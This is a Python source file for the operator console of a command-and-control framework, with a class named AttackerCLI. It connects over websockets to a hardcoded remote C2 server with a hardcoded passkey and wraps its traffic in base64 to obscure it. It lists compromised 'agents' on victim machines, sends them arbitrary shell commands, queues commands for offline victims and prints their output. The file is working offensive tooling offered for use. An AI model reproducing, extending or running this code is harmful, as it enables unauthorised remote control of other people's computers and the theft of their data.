import asyncio
import websockets
import json
import base64
from prompt_toolkit import PromptSession
from prompt_toolkit.patch_stdout import patch_stdout
from prompt_toolkit.styles import Style

# --- OBFUSCATION UTILS (Matches Server/Client) ---
def wrap(data_dict):
    """Encodes dict to base64 string for transit."""
    json_str = json.dumps(data_dict)
    return base64.b64encode(json_str.encode()).decode()

def unwrap(b64_str):
    """Decodes base64 string back to dict."""
    decoded = base64.b64decode(b64_str.encode()).decode()
    return json.loads(decoded)

class AttackerCLI:
    def __init__(self, uri, passkey):
        self.uri = uri
        self.passkey = passkey
        self.active_agents = []
        self.current_target = None
        self.session = PromptSession()

    async def listen_for_responses(self, websocket):
        """Asynchronous listener for server updates."""
        try:
            async for message in websocket:
                data = unwrap(message)
                
                # REPRODUCED: Handling responses from agents
                if "response" in data:
                    print(f"\n[+] {data['from']} output:\n{data['response']}")
                
                # REPRODUCED: Handling dictionary-based agent list
                elif "agents" in data:
                    if isinstance(data["agents"], dict):
                        self.active_agents = list(data["agents"].keys())
                    else:
                        self.active_agents = data["agents"]
                    print(f"\n[*] Discovered Agents: {', '.join(self.active_agents) if self.active_agents else 'None'}")
                
                # REPRODUCED: Status and Queueing notifications
                elif "status" in data:
                    if data["status"] == "queued":
                        print(f"[*] Command queued for offline target: {data.get('target')}")
                    else:
                        print(f"[*] Server Status: {data['status']}")
                
                elif "error" in data:
                    print(f"[!] Server Error: {data['error']}")

        except Exception as e:
            print(f"\n[!] Connection to C2 lost: {e}")

    def get_prompt(self):
        """Dynamic prompt based on targeting."""
        if self.current_target:
            return f"({self.current_target}) > "
        return "C2-Main > "

    async def run(self):
        try:
            async with websockets.connect(self.uri) as websocket:
                # 1. Auth Handshake
                await websocket.send(wrap({"type": "admin", "passkey": self.passkey}))

                # 2. Start background receiver
                with patch_stdout():
                    listener_task = asyncio.create_task(self.listen_for_responses(websocket))

                    print("--- C2 INTERACTIVE DASHBOARD ---")
                    print("Commands: 'list', 'interact <id>', 'back', 'exit'")

                    while True:
                        try:
                            user_input = await self.session.prompt_async(self.get_prompt())
                            user_input = user_input.strip()
                            if not user_input: continue
                            
                            parts = user_input.split()
                            cmd_type = parts[0].lower()

                            # --- NAVIGATION LOGIC ---
                            if cmd_type == "exit":
                                break
                            
                            elif cmd_type == "list":
                                await websocket.send(wrap({"type": "admin", "passkey": self.passkey}))
                            
                            elif cmd_type == "interact":
                                if len(parts) > 1:
                                    self.current_target = parts[1]
                                    print(f"[*] Focused on {self.current_target}")
                                else:
                                    print("[!] Error: Provide agent ID (e.g. interact user@pc)")
                            
                            elif cmd_type == "back":
                                self.current_target = None
                                print("[*] Returned to main menu.")

                            # --- TASKING LOGIC ---
                            else:
                                if self.current_target:
                                    # Send whole input as command to focused target
                                    payload = {"target": self.current_target, "cmd": user_input}
                                    await websocket.send(wrap(payload))
                                elif ":" in user_input:
                                    # Support manual id:command format
                                    target_part, cmd_part = user_input.split(":", 1)
                                    payload = {"target": target_part.strip(), "cmd": cmd_part.strip()}
                                    await websocket.send(wrap(payload))
                                else:
                                    # FIX: Catch typos instead of sending them to target 'None'
                                    print(f"[!] Unknown command '{cmd_type}'. Use 'interact <id>' or 'list'.")

                        except KeyboardInterrupt:
                            continue

                    listener_task.cancel()

        except Exception as e:
            print(f"[!] Connection Error: {e}")

if __name__ == "__main__":
    C2_URI = "wss://a-9hn7.onrender.com/" 
    PASSKEY = "37ffe20e4f80778c099183129d50f1be434cd5d322407c0b1e19934052f6094c"
    
    cli = AttackerCLI(C2_URI, PASSKEY)
    asyncio.run(cli.run())